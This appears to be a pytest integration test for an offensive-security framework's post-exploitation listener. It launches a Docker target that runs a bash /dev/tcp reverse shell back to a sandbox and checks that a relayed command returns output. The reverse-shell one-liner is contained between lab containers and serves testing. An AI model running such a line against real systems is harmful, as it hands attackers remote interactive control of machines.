"""Integration proof: a reverse shell actually LANDS in the sandbox and is
interactive. A target container on ops-net runs a bash reverse shell back to
the sandbox; ReverseListener must catch the connection AND relay a command
whose output (uid) comes back. This validates the foothold/callback execution
chain end-to-end — the same path the VPN sidecar uses against VPN targets.

Gated: needs a live Docker daemon + the Kali image + ops-net. Skipped when
Docker is unavailable; run the suite with Docker up (or `-m integration`).
"""
import contextlib
import time

import pytest

from hellhound.postex.reverse_listener import ReverseListener
from hellhound.sandbox import Sandbox
from hellhound.sandbox.docker_sandbox import DEFAULT_IMAGE, _docker_client

_PORT = 4455  # within ReverseListener's 4444-4499 range


def _docker_ok() -> bool:
    try:
        _docker_client().ping()
        return True
    except Exception:
        return False


@pytest.mark.integration
@pytest.mark.skipif(not _docker_ok(), reason="docker daemon not available")
def test_reverse_shell_lands_and_is_interactive() -> None:
    sb = Sandbox.default()
    sb.start()
    target = None
    try:
        lhost = sb.bridge_ip  # the address the target connects back to
        lst = ReverseListener.start(sandbox=sb, listener_id="L-itest", port=_PORT)

        client = _docker_client()
        # Target on the SAME ops-net network keeps trying to call back.
        revsh = (
            f"for i in $(seq 1 30); do bash -i >& /dev/tcp/{lhost}/{_PORT} 0>&1; "
            "sleep 1; done"
        )
        target = client.containers.run(
            DEFAULT_IMAGE, network="ops-net", detach=True, remove=True,
            command=["bash", "-c", "sleep 2; " + revsh],
        )

        # Retry-poll for the connect-back (avoids fixed-sleep flakiness).
        banner = ""
        for _ in range(20):
            banner += lst.poll()
            if "Connection from" in banner:
                break
            time.sleep(1)
        assert "Connection from" in banner, f"no connect-back: {banner!r}"

        # The shell must relay a command and return its output.
        lst.send("echo LANDED_$(id -u)")
        out = ""
        for _ in range(15):
            out += lst.poll()
            if "LANDED_0" in out:
                break
            time.sleep(1)
        assert "LANDED_0" in out, f"shell not interactive: {out!r}"
    finally:
        if target is not None:
            with contextlib.suppress(Exception):
                target.stop(timeout=3)
        sb.stop()
